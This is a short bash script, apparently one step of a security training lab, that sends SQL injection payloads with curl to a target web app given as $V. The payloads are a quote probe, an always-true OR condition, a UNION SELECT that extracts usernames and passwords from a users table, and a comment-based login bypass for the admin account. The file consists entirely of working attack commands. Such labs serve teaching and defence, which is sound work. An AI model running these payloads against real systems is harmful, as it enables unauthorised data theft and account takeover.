#!/bin/bash
# 03｜SQL Injection：攻。看回應裡的 query，就知道輸入落在 SQL 的哪裡
. "$(dirname "$0")/lib.sh"
run "curl -s '$V/search?name=Apple'"
run "curl -s -G $V/search --data-urlencode \"name=Apple'\""
run "curl -s -G $V/search --data-urlencode \"name=' OR '1'='1\""
run "curl -s -G $V/search --data-urlencode \"name=%' UNION SELECT id,username,password FROM users--\""
run "curl -s -X POST $V/login -d \"username=admin'--&password=anything\""
